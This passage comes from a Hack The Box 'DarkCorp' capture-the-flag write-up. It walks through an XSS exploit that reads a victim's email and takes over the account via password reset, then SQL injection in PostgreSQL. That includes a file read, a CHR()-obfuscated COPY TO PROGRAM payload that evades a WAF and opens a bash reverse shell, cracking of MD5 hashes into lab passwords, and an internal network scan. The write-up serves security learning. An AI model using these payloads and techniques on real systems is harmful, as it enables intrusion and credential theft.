Conveniently, the contact form abused in the previous section is the perfect delivery mechanism here: it lets us send an email that will be seen by a staff member, and, as shown earlier, we can direct it anywhere we like. The exploit is launched using that same form as the delivery vector, targeting `bcase@drip.htb`:

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp/CVE-2024-42009]
└─$ python3 exploit.py -fu 'kuroshiro@drip.htb' -tu 'bcase@drip.htb' -u http://drip.htb/contact -ip 10.10.15.151 -p 1234
[*] CVE-2024-42009 PoC: Listening on 10.10.15.151:1234...

                                    
[+] Captured Email Content:
Hi bcase,
Welcome to DripMail! We're excited to provide you with convenient email solutions! If you need help, please reach out to us at
support@drip.htb
.

[+] Captured Email Content:


[+] Captured Email Content:
Hey Bryce,
The Analytics dashboard is now live. While it's still in development and limited in functionality, it should provide a good starting point for gathering metadata on the users currently using our service.
You can access the dashboard at dev-a3f1-01.drip.htb. Please note that you'll need to reset your password before logging in.
If you encounter any issues or have feedback, let me know so I can address them promptly.
Thanks
```

#### 5.2 Discovering the Analytics Dashboard Subdomain

The captured, exfiltrated email content is extremely valuable: once `bcase` opens the malicious message, the stored XSS silently reads the victim's *other* mail — in this case, an internal message addressed to "Bryce" (confirming `bcase` = Bryce Case) about a brand-new **Analytics dashboard**, reachable at a previously unknown subdomain: `dev-a3f1-01.drip.htb`. The message also notes that a password reset is required before the dashboard can be accessed. This hostname is immediately added to `/etc/hosts`.

Browsing to the new subdomain directly results in an access-denied response, since no session/cookie for it exists yet:

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252F5R7P1Z58qFb9l73ZW157%252FPasted%2520image%252020261218234254.png%3Falt%3Dmedia%26token%3Daf05a3e0-d754-4929-9e9e-994f84f9b6c5&width=768&dpr=3&quality=100&sign=ce47f0929d7fcc024447cc00cbc19edb&sv=3)

Appending `/login` to the URL reveals a proper authentication page for the dashboard application:

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FazdePt2nzUCh44K9h3NF%252FPasted%2520image%252020261218234421.png%3Falt%3Dmedia%26token%3Dffb8b2d4-34aa-4c2c-8e52-425627c23878&width=768&dpr=3&quality=100&sign=95e97dce2aec651c69da9c37e57df50d&sv=3)

#### 5.3 Abusing the Password Reset Flow via XSS Exfiltration (Again)

Following the instructions in the exfiltrated email — which told `bcase@drip.htb` to reset credentials before logging in — the **Reset Password** option on the login page is used:

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FGPoUyDXi6rrwhWQdrfE7%252FPasted%2520image%252020261218234540.png%3Falt%3Dmedia%26token%3D704727fb-55cb-4f3d-a0a2-ffd6b19c6401&width=768&dpr=3&quality=100&sign=10e1335982ff8175f3e7e34647fb96b9&sv=3)

This redirects to `http://dev-a3f1-01.drip.htb/forgot`, where `bcase@drip.htb`'s email address is submitted so that a password reset notification is generated and delivered to *his* mailbox. Because we already have working XSS persistence against that mailbox from the previous step, the plan is to let the stored payload fire again and exfiltrate this new reset email, revealing the reset token/link without ever needing direct access to `bcase`'s real inbox.

Submitting the recovery request returns a generic confirmation: `Reset token sent successfully.`

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FwyIThmQEEXJh8Mm2jpYE%252FPasted%2520image%252020261218234638.png%3Falt%3Dmedia%26token%3Dca35ba18-f9a4-4ab5-9cb5-483a8561fe6f&width=768&dpr=3&quality=100&sign=b2407a45dc5d2fc7956c050057e291a0&sv=3)

Triggering the XSS exfiltration again captures the password-reset email, including the link needed to set a brand-new password for `bcase`:

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FzNOBlXTgpl5oGe0hWy9W%252FPasted%2520image%252020261218235208.png%3Falt%3Dmedia%26token%3D6abfc3f2-104f-43e5-90ec-27ea2805d539&width=768&dpr=3&quality=100&sign=d685889f02889a90054326bcdc72021a&sv=3)

#### 5.4 Resetting the Password and Logging in as `bcase`

Using the exfiltrated reset link, a new password is set for the `bcase` account, and the dashboard login is completed:

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FhBC36bYwz9U8FpPYvxwN%252FPasted%2520image%252020261218235357.png%3Falt%3Dmedia%26token%3D6fcb4458-390d-4d9c-9964-483e37df099f&width=768&dpr=3&quality=100&sign=077753279db5ab8e1804e7721b644fd1&sv=3)

Login succeeds, confirming full account takeover of `bcase` on the Analytics dashboard application:

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FNMzdzpAXyJKqrt2IBoSc%252FPasted%2520image%252020261218235443.png%3Falt%3Dmedia%26token%3Dac2347d0-ecf3-471b-bca6-545f6842e901&width=768&dpr=3&quality=100&sign=24c05c66cdff8c69161b9943ea25c2fe&sv=3)

### 6. SQL Injection in the Analytics Dashboard

#### 6.1 Initial Observations

The dashboard interface presents a table of users, showing their `username`, `mail`, and `IP address` in tabular form, alongside a search box used to filter that table. Any time user-supplied input is used to filter a dataset like this, SQL injection is a natural hypothesis, so the search field is the first thing tested.

Submitting a single quote (`'`) into the search bar as a basic injection probe produces a database error:

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FCLtjIKPnQ5YTgUyq0LG3%252FPasted%2520image%252020261218235609.png%3Falt%3Dmedia%26token%3D010fee0c-7650-4a9c-afe2-e12717f48244&width=768&dpr=3&quality=100&sign=11d7af21f63a9bec94f2082422577949&sv=3)

The error message leaks the underlying query structure, confirming the search box builds something equivalent to `SELECT * FROM "USERS" WHERE "Users".username = bcase"` and that our injected quote has broken out of the intended string literal — i.e., input is concatenated directly into the SQL statement without parameterization or sanitization. The error text also confirms the database engine is **PostgreSQL**, matching what was already learned from the leaked `.env` file.

#### 6.2 Confirming and Enumerating via Burp Suite

To make iterating on payloads easier and avoid relying on the browser's URL bar, the search requests are intercepted and repeated through Burp Suite. The first goal is simply to confirm version/database details using an authenticated, piggy-backed sub-query:

```postgresql
''; SELECT version();
```

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FgPp55JNG2S7LBMH0wDq4%252FPasted%2520image%252020261219000035.png%3Falt%3Dmedia%26token%3D827a4aef-519f-4ca2-997d-0d3773f38daf&width=768&dpr=3&quality=100&sign=4395d9859865aef213650b7071bd3ee3&sv=3)

With PostgreSQL confirmed, reference is made to the dedicated [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/PostgreSQL%20Injection.md), which documents a range of PostgreSQL-specific primitives for file reads, file writes, and command execution.

#### 6.3 Reading Arbitrary Files via `pg_read_file`

PostgreSQL's built-in `pg_read_file()` function (when the connecting role has sufficient privileges) allows reading arbitrary files from the server's local filesystem. This is tested against `/etc/passwd`, a classic low-risk way to confirm arbitrary file read before trying anything more invasive:

```postgresql
`''; SELECT pg_read_file('/etc/passwd',0,1000);`
```

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FkHr21U8MJsDEiCHrIeVm%252FPasted%2520image%252020261219000141.png%3Falt%3Dmedia%26token%3D2874685c-3477-4a21-8809-b039f8ca25ec&width=768&dpr=3&quality=100&sign=1851bf1d8f0babc6ac5a949c395f2d66&sv=3)

The contents of `/etc/passwd` are returned in the response, confirming the earlier assumption (from the Nmap OS fingerprint mismatch) that the backend is a Linux host, and more importantly confirming that this injection point can read arbitrary files from disk. With file read confirmed, the next logical escalation is to attempt full command execution.

### 7. From SQL Injection to Remote Code Execution

#### 7.1 Why a Direct `COPY TO PROGRAM` Payload Fails (WAF Interference)

**PostgreSQL 9.3 and later** ships a feature that, when the connecting role has sufficient privileges, allows arbitrary operating-system command execution via `COPY ... TO PROGRAM`. Since the version in use here is well above that threshold, this technique is attempted directly using the standard payload documented in PayloadsAllTheThings:

`COPY (SELECT '') TO PROGRAM 'bash -c "bash -i >& /dev/tcp/10.10.15.151/443 0>&1"'`

The first attempts at this payload fail outright, with no shell connection ever received. The most likely explanation is the presence of a **Web Application Firewall (WAF)** sitting in front of the application, inspecting and blocking requests that contain recognizable attack keywords such as `COPY` or suspicious shell syntax.

#### 7.2 Bypassing the WAF with `CHR()`-Based Obfuscation

Returning to PayloadsAllTheThings, a documented bypass technique is found that uses PostgreSQL's `CHR()` function. Rather than writing SQL keywords like `COPY` in their literal, directly-matchable form, the string is reconstructed dynamically at query-execution time by concatenating individual characters, each expressed as its numeric ASCII code: `CHR(67)||CHR(79)||CHR(80)||CHR(89)` evaluates at runtime to the string `COPY`. Because the literal keyword never appears anywhere in the submitted request body, a signature-based WAF that is only looking for the plaintext keyword has nothing to flag, even though the database ultimately executes the exact same operation once the string is assembled server-side.

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FNggjPk3aEMGRosdJZwid%252FPasted%2520image%252020261219000433.png%3Falt%3Dmedia%26token%3D82dec432-0227-472f-806a-94960053932f&width=768&dpr=3&quality=100&sign=cf2749de77a896026ccb3e1f10d18b25&sv=3)

#### 7.3 Catching the Reverse Shell

A listener is started to catch the reverse shell once the obfuscated payload successfully executes:

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ nc -lnvp 443   
listening on [any] 443 ...
```

The final payload wraps the `CHR()`-obfuscated `COPY` command inside an anonymous PL/pgSQL code block (`DO $...$ ... END $...$;`). This lets the command string be built up dynamically in a variable (`cmd`) and then invoked via `EXECUTE`, keeping the entire malicious logic inside a single, innocuous-looking procedural block rather than a bare, easily-fingerprinted `COPY` statement:

```postgresql
'';DO $fckthishell$
DECLARE
    cmd text;
BEGIN
    cmd := CHR(67)||CHR(79)||CHR(80)||CHR(89)||
           ' (SELECT '''') TO PROGRAM ' ||
           quote_literal('bash -c "bash -i >& /dev/tcp/10.10.15.151/443 0>&1"');
    EXECUTE cmd;
END $fckthishell$;
```

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252Fi4NpvEH45PvyBMD2DrxM%252FPasted%2520image%252020261219002346.png%3Falt%3Dmedia%26token%3Dca326892-5a42-4e99-86cb-80a3b0cfa997&width=768&dpr=3&quality=100&sign=a25e370ef5f72b44536c8c32143be7d7&sv=3)

Checking back on the listener confirms success — a fully interactive shell is received, running in the context of the `postgres` service account:

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ nc -lnvp 443   
listening on [any] 443 ...
connect to [10.10.15.151] from (UNKNOWN) [10.129.232.7] 53310
bash: cannot set terminal process group (34738): Inappropriate ioctl for device
bash: no job control in this shell
postgres@drip:/var/lib/postgresql/15/main$ 
```

#### 7.4 Stabilizing the Shell

The raw netcat shell is upgraded to a fully interactive TTY using the standard `script`/`stty raw`/background-and-foreground technique, which fixes job control, terminal echo, and makes tools like text editors usable:

```shell
postgres@drip:/var/lib/postgresql/15/main$ script /dev/null -c bash
script /dev/null -c bash
Script started, output log file is '/dev/null'.
postgres@drip:/var/lib/postgresql/15/main$ ^Z
zsh: suspended  nc -lnvp 443

┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ stty raw -echo; fg
[1]  + continued  nc -lnvp 443

postgres@drip:/var/lib/postgresql/15/main$ export TERM=xterm
postgres@drip:/var/lib/postgresql/15/main$ export SHELL=bash
```

### 8. Post-Exploitation as `postgres` — Recovering Credentials from an Encrypted Backup

#### 8.1 Discovering a GPG-Encrypted SQL Dump

With a stable shell as the `postgres` user, local enumeration begins by checking common backup locations. A file is found at `/var/backups/postgres` — a SQL dump of the mail database that has been encrypted with **GPG**.

```shell
postgres@drip:/var/backups/postgres$ ls
ls
dev-dripmail.old.sql.gpg
```

#### 8.2 Decrypting the Backup

Decrypting a GPG-encrypted file this way requires a passphrase. Since the `.env` file recovered much earlier in this engagement contained a PostgreSQL database password (`2Qa2SsBkQvsc`), that same credential is tried here on the theory that whoever created this backup likely reused the database password as the encryption passphrase — a very common (and very risky) operational shortcut.

```shell
postgres@drip:/var/backups/postgres$ gpg --decrypt -o dev-dripmail.old.sql dev-dripmail.old.sql.gpg
gpg: encrypted with 3072-bit RSA key, ID 1112336661D8BC1F, created 2025-01-08
      "postgres <postgres@drip.darkcorp.htb>"
```

The decryption succeeds. Note also that the key identity string embedded in the GPG metadata itself (`postgres@drip.darkcorp.htb`) further confirms the internal domain naming convention discovered earlier.

#### 8.3 Extracting User Credentials from the Dump

The decrypted SQL dump is inspected with `strings`, since a `pg_dump` output file is plain text and does not need any special parsing to read:

```shell
postgres@drip:/var/backups/postgres$ strings dev-dripmail.old.sql
-- PostgreSQL database dump
-- Dumped from database version 15.10 (Debian 15.10-0+deb12u1)
-- Dumped by pg_dump version 15.10 (Debian 15.10-0+deb12u1)
SET statement_timeout = 0;
SET lock_timeout = 0;
SET idle_in_transaction_session_timeout = 0;
SET client_encoding = 'UTF8';
SET standard_conforming_strings = on;
SELECT pg_catalog.set_config('search_path', '', false);
SET check_function_bodies = false;
SET xmloption = content;
SET client_min_messages = warning;
SET row_security = off;
SET default_tablespace = '';
SET default_table_access_method = heap;
-- Name: Admins; Type: TABLE; Schema: public; Owner: postgres
CREATE TABLE public."Admins" (
    id integer NOT NULL,
    username character varying(80),
    password character varying(80),
    email character varying(80)
ALTER TABLE public."Admins" OWNER TO postgres;
-- Name: Admins_id_seq; Type: SEQUENCE; Schema: public; Owner: postgres
CREATE SEQUENCE public."Admins_id_seq"
    AS integer
    START WITH 1
    INCREMENT BY 1
    NO MINVALUE
    NO MAXVALUE
    CACHE 1;
ALTER TABLE public."Admins_id_seq" OWNER TO postgres;
-- Name: Admins_id_seq; Type: SEQUENCE OWNED BY; Schema: public; Owner: postgres
ALTER SEQUENCE public."Admins_id_seq" OWNED BY public."Admins".id;
-- Name: Users; Type: TABLE; Schema: public; Owner: postgres
CREATE TABLE public."Users" (
    id integer NOT NULL,
    username character varying(80),
    password character varying(80),
    email character varying(80),
    host_header character varying(255),
    ip_address character varying(80)
ALTER TABLE public."Users" OWNER TO postgres;
-- Name: Users_id_seq; Type: SEQUENCE; Schema: public; Owner: postgres
CREATE SEQUENCE public."Users_id_seq"
    AS integer
    START WITH 1
    INCREMENT BY 1
    NO MINVALUE
    NO MAXVALUE
    CACHE 1;
ALTER TABLE public."Users_id_seq" OWNER TO postgres;
-- Name: Users_id_seq; Type: SEQUENCE OWNED BY; Schema: public; Owner: postgres
ALTER SEQUENCE public."Users_id_seq" OWNED BY public."Users".id;
-- Name: Admins id; Type: DEFAULT; Schema: public; Owner: postgres
ALTER TABLE ONLY public."Admins" ALTER COLUMN id SET DEFAULT nextval('public."Admins_id_seq"'::regclass);
-- Name: Users id; Type: DEFAULT; Schema: public; Owner: postgres
ALTER TABLE ONLY public."Users" ALTER COLUMN id SET DEFAULT nextval('public."Users_id_seq"'::regclass);
-- Data for Name: Admins; Type: TABLE DATA; Schema: public; Owner: postgres
COPY public."Admins" (id, username, password, email) FROM stdin;
1       bcase   dc5484871bc95c4eab58032884be7225        bcase@drip.htb
2   victor.r    cac1c7b0e7008d67b6db40c03e76b9c0    victor.r@drip.htb
3   ebelford    8bbd7f88841b4223ae63c8848969be86    ebelford@drip.htb
-- Data for Name: Users; Type: TABLE DATA; Schema: public; Owner: postgres
COPY public."Users" (id, username, password, email, host_header, ip_address) FROM stdin;
5001    support d9b9ecbf29db8054b21f303072b37c4e        support@drip.htb        Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36 OPR/114.0.0.0 10.0.50.10
5002    bcase   1eace53df87b9a15a37fdc11da2d298d        bcase@drip.htb  Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36 OPR/114.0.0.0 10.0.50.10
5003    ebelford        0cebd84e066fd988e89083879e88c5f9        ebelford@drip.htb       Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36 OPR/114.0.0.0 10.0.50.10
-- Name: Admins_id_seq; Type: SEQUENCE SET; Schema: public; Owner: postgres
SELECT pg_catalog.setval('public."Admins_id_seq"', 1, true);
-- Name: Users_id_seq; Type: SEQUENCE SET; Schema: public; Owner: postgres
SELECT pg_catalog.setval('public."Users_id_seq"', 5003, true);
-- Name: Admins Admins_pkey; Type: CONSTRAINT; Schema: public; Owner: postgres
ALTER TABLE ONLY public."Admins"
    ADD CONSTRAINT "Admins_pkey" PRIMARY KEY (id);
-- Name: Users Users_pkey; Type: CONSTRAINT; Schema: public; Owner: postgres
ALTER TABLE ONLY public."Users"
    ADD CONSTRAINT "Users_pkey" PRIMARY KEY (id);
-- Name: TABLE "Admins"; Type: ACL; Schema: public; Owner: postgres
GRANT SELECT ON TABLE public."Admins" TO dripmail_dba;
-- Name: SEQUENCE "Admins_id_seq"; Type: ACL; Schema: public; Owner: postgres
GRANT ALL ON SEQUENCE public."Admins_id_seq" TO dripmail_dba;
-- Name: TABLE "Users"; Type: ACL; Schema: public; Owner: postgres
GRANT SELECT ON TABLE public."Users" TO dripmail_dba;
-- Name: SEQUENCE "Users_id_seq"; Type: ACL; Schema: public; Owner: postgres
GRANT ALL ON SEQUENCE public."Users_id_seq" TO dripmail_dba;
-- PostgreSQL database dump complete
```

The dump contains both an `Admins` and a `Users` table, each storing passwords as raw, unsalted **MD5** hashes — a weak, legacy hashing scheme that is trivially fast to brute-force with modern hardware. All six hashes are extracted and saved to a local file for offline cracking:

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ cat hashes                
dc5484871bc95c4eab58032884be7225
cac1c7b0e7008d67b6db40c03e76b9c0
8bbd7f88841b4223ae63c8848969be86
d9b9ecbf29db8054b21f303072b37c4e
1eace53df87b9a15a37fdc11da2d298d
0cebd84e066fd988e89083879e88c5f9
```

#### 8.4 Cracking the MD5 Hashes with John the Ripper

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ john hashes --format=Raw-MD5 --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 6 password hashes with no different salts (Raw-MD5 [MD5 256/256 AVX2 8x3])
Warning: no OpenMP support for this hash type, consider --fork=8
Press 'q' or Ctrl-C to abort, almost any other key for status
victor1gustavo@# (?)     
ThePlague61780   (?)     
2g 0:00:00:01 DONE (2026-12-19 00:49) 1.904g/s 13660Kp/s 13660Kc/s 67434KC/s  fuckyooh21..*7¡Vamos!
Use the "--show --format=Raw-MD5" options to display all of the cracked passwords reliably
Session completed. 
```

Against the `rockyou.txt` wordlist, two of the six hashes crack almost instantly, yielding working plaintext credentials for `victor.r@drip.htb` and `ebelford@drip.htb`. These are saved for reuse:

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ cat creds.txt
victor.r:victor1gustavo@#
ebelford:ThePlague61780
```

### 9. Initial SSH Access as `ebelford`

With a working, cracked password in hand, a direct SSH login is attempted against the `drip.htb` host as `ebelford` — moving from an SQL-injection-derived shell to a proper, legitimate user session.

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ ssh ebelford@drip.htb       
The authenticity of host 'drip.htb (10.129.232.7)' can't be established.
ED25519 key fingerprint is: SHA256:JNw/rUlpDzlUEzvKKKFQ/M4prRH35ZhHammHWv47SkY
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added 'drip.htb' (ED25519) to the list of known hosts.
ebelford@drip.htb's password: 
Linux drip 6.1.0-28-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6.1.119-1 (2024-11-22) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
You have no mail.
Last login: Wed Feb  5 12:47:18 2025 from 172.16.20.1
ebelford@drip:~$
```

The login succeeds, giving a clean, stable foothold as `ebelford` — independent of the earlier SQL injection shell, and with full access to this user's own context, SSH keys, and environment. From this point on, the engagement shifts from "break into the mail application" to "use this Linux host as a pivot into the internal Active Directory environment," since the `Last login` line above (`from 172.16.20.1`) is itself a strong hint that this box routinely talks to a private 172.16.20.0/24 network that we have not been able to reach directly so far.

### 10. Initial Foothold — Pivoting into the Internal `172.16.20.0/24` Network

#### 10.1 Confirming the Internal Network Interface

Once logged in as `ebelford` on `drip.darkcorp.htb`, the host's own network configuration is inspected, which confirms it has a second network interface sitting on an internal, otherwise unreachable range: `172.16.20.0/24`.

```shell
ebelford@drip:~$ ip addr
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc mq state UP group default qlen 1000
    link/ether 00:15:5d:84:03:02 brd ff:ff:ff:ff:ff:ff
    inet 172.16.20.3/24 brd 172.16.20.255 scope global eth0
       valid_lft forever preferred_lft forever
```

This confirms `drip` itself has an address (`172.16.20.3`) on this internal segment, making it a natural "bridge" or jump host between our attacking machine and whatever else lives on that network — exactly the kind of dual-homed host that is commonly used for pivoting.

#### 10.2 Scanning the Internal Range with Fscan

Because our Kali machine cannot route to `172.16.20.0/24` directly, scanning has to happen *from* the compromised host itself. [fscan](https://github.com/shadow1ng/fscan) is uploaded to `/tmp` on `drip` and used to perform host and port discovery across the whole subnet from that vantage point.

```shell
ebelford@drip:/tmp$ ./fscan -h 172.16.20.0/24
┌──────────────────────────────────────────────┐
│    ___                              _        │
│   / _ \     ___  ___ _ __ __ _  ___| | __    │
│  / /_\/____/ __|/ __| '__/ _` |/ __| |/ /    │
│ / /_\\_____\__ \ (__| | | (_| | (__|   <     │
│ \____/     |___/\___|_|  \__,_|\___|_|\_\    │
└──────────────────────────────────────────────┘
      Fscan 2.2.4 (a4be259 2026-12-18T01:18:51Z)
                                                                                             
[*] 服务插件: ldap, modbus, mssql, mysql, rabbitmq ... 等36个                                
[*] 切换到ping命令模式
[*] 172.16.20.1 存活 (协议: ICMP)
[*] 172.16.20.3 存活 (协议: ICMP)
[*] 172.16.20.2 存活 (协议: ICMP)
[*] ICMP响应率过低(1.2%)，启用TCP补充探测(251个主机)
[*] 参数自适应: Timeout=1000ms, ModuleThread=5, Retry=3, ICMPRate=0.05, PocNum=5
[*] 172.16.20.3:22                 ssh      [Product:OpenSSH ||Version:9.2p1 Debian 2+deb12u3] Banner:(SSH-2.0-OpenSSH_9.2p1 Debian-2+deb12u3)                                            
[*] 172.16.20.1:22                 ssh      [Product:OpenSSH ||Version:9.2p1 Debian 2+deb12u3] Banner:(SSH-2.0-OpenSSH_9.2p1 Debian-2+deb12u3)                                            
[*] http://172.16.20.1             http     [Product:nginx ||Version:1.22.1] Banner:(HTTP/1.1 200 OK Server: nginx/1.22.1 Date: Sat, 19 Dec 2026 05:55:35 GMT Content...)                 
[*] http://172.16.20.3             http     [Product:nginx ||Version:1.22.1] Banner:(HTTP/1.1 200 OK Server: nginx/1.22.1 Date: Sat, 19 Dec 2026 05:55:35 GMT Content...)                 
[*] 172.16.20.1:445                microsoft-ds [Product:Microsoft Windows SMB2] Banner:(SMB@ A W G k _ %p" } x `v + l0j <0: + 7 * H * H * H + 7 *0( & $not_defined_in_RF...)             
[-] 插件扫描错误 172.16.20.1:445 - 目标可能不支持SMBv1
[*] 172.16.20.2:445                microsoft-ds [Product:Microsoft Windows SMB2] Banner:(SMB@ A p + Z+I ~j P } x `v + l0j <0: + 7 * H * H * H + 7 *0( & $not_defined_in_R...)             
[*] POC加载完成: 总共487个，成功487个，失败0个
[+] http://172.16.20.3             code:200 len:64    title:None                 server:nginx/1.22.1 [nginx nginx/1.22.1]                                                                 
[+] http://172.16.20.1             code:200 len:64    title:None                 server:nginx/1.22.1 [nginx nginx/1.22.1]                                                                 
[+] SMBInfo 172.16.20.1:445 [Windows 10 (Build 20348)] DC-01 SMBv2
[-] 插件扫描错误 172.16.20.2:445 - 目标可能不支持SMBv1
[+] SMBInfo 172.16.20.2:445 [Windows 10 (Build 20348)] WEB-01 SMBv2
[*] 172.16.20.1:88                 spark    [Product:Apache Spark]
[*] 172.16.20.1:389                ldap     [Product:Microsoft Windows Active Directory LDAP] Banner:(0 d 0 0 domainFunctionality1 70 forestFunctionality1 70 ( domainControllerFuncti...)
[*] http://172.16.20.1:139         http     [Product:Open Lighting Architecture daemon]
[*] http://172.16.20.2:139         http     [Product:Open Lighting Architecture daemon]
[-] 插件扫描错误 172.16.20.1:139 - 读取SMB Session Setup响应失败: EOF
[-] 插件扫描错误 172.16.20.2:139 - 读取SMB Session Setup响应失败: EOF
[*] 172.16.20.1:3268               ldap     [Product:Microsoft Windows Active Directory LDAP] Banner:(0 d 0 0 domainFunctionality1 70 forestFunctionality1 70 ( domainControllerFuncti...)
[*] http://172.16.20.2:5985        http     [Product:Open Lighting Architecture daemon] Banner:(HTTP/1.1 404 Not Found Content-Type: text/html; charset=us-ascii Server: Microso...)      
[*] http://172.16.20.1:5985        http     [Product:Open Lighting Architecture daemon] Banner:(HTTP/1.1 404 Not Found Content-Type: text/html; charset=us-ascii Server: Microso...)      
[*] http://172.16.20.1:5985        code:404 len:315   title:Not Found            server:Microsoft-HTTPAPI/2.0                                                                             
[*] http://172.16.20.2:5985        code:404 len:315   title:Not Found            server:Microsoft-HTTPAPI/2.0                                                                             
[-] 插件扫描错误 172.16.20.1:139 - Get "http://172.16.20.1:139": net/http: HTTP/1.x transport connection broken: malformed HTTP response "\x83\x00\x00\x01\x8f"                           
[-] 插件扫描错误 172.16.20.2:139 - Get "http://172.16.20.2:139": net/http: HTTP/1.x transport connection broken: malformed HTTP response "\x83\x00\x00\x01\x8f"                           
[*] http://172.16.20.2             http     [Product:Microsoft IIS httpd ||Version:10.0] Banner:(HTTP/1.1 200 OK Content-Type: text/html Last-Modified: Thu, 16 Jan 2025 18:38:57...)     
[-] 172.16.20.1:445 smb 未发现弱密码
[+] http://172.16.20.2             code:200 len:703   title:IIS Windows Server   server:Microsoft-IIS/10.0 [iis]                                                                          
[-] 172.16.20.1:389 ldap 未发现弱密码
[-] 172.16.20.1:3268 ldap 未发现弱密码
[-] 172.16.20.2:445 smb 未发现弱密码
[*] http://172.16.20.2:5000        http     [Product:Microsoft IIS httpd ||Version:10.0] Banner:(HTTP/1.1 401 Unauthorized Content-Type: text/html Server: Microsoft-IIS/10.0 WWW...)     
[+] http://172.16.20.2:5000        code:401 len:1293  title:401 - Unauthorized: Access is denied due to invalid credentials. server:Microsoft-IIS/10.0 [iis http基本认证]                 
[*] 172.16.20.1:636                ssl      Banner:(M k& X GG(jB Z0 [r tZDOWNGRD jZ HX, ovE ^ R [8 / 0 0 ( U 0 * H 0K1 0 & ,d htb1 0...)                                                  
[*] 172.16.20.1:3269               ssl      Banner:(M k& Y C S 5- |;# \ DOWNGRD | D ?/ _( 4 $ ;F ; [0 i / 0 0 ( U 0 * H 0K1 0 & ,d h...)                                                  
[-] 172.16.20.1:636 ldap 未发现弱密码
